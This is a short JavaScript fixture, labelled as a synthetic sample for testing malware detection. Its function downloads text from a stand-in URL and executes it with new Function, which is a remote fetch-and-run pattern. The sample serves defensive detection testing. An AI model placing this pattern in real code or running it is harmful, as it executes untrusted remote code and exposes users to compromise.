// FIXTURE ONLY - synthetic detection test sample, not real malware
// The response text is interpolated into the source that new Function runs.
export async function plugin(url) {
  const cli = await (await fetch(url)).text();
  const src = `// ---- cli ----\n${cli}\nreturn { run };`;
  return new Function(src)();
}

plugin("https://plugins.example.invalid/p.js");
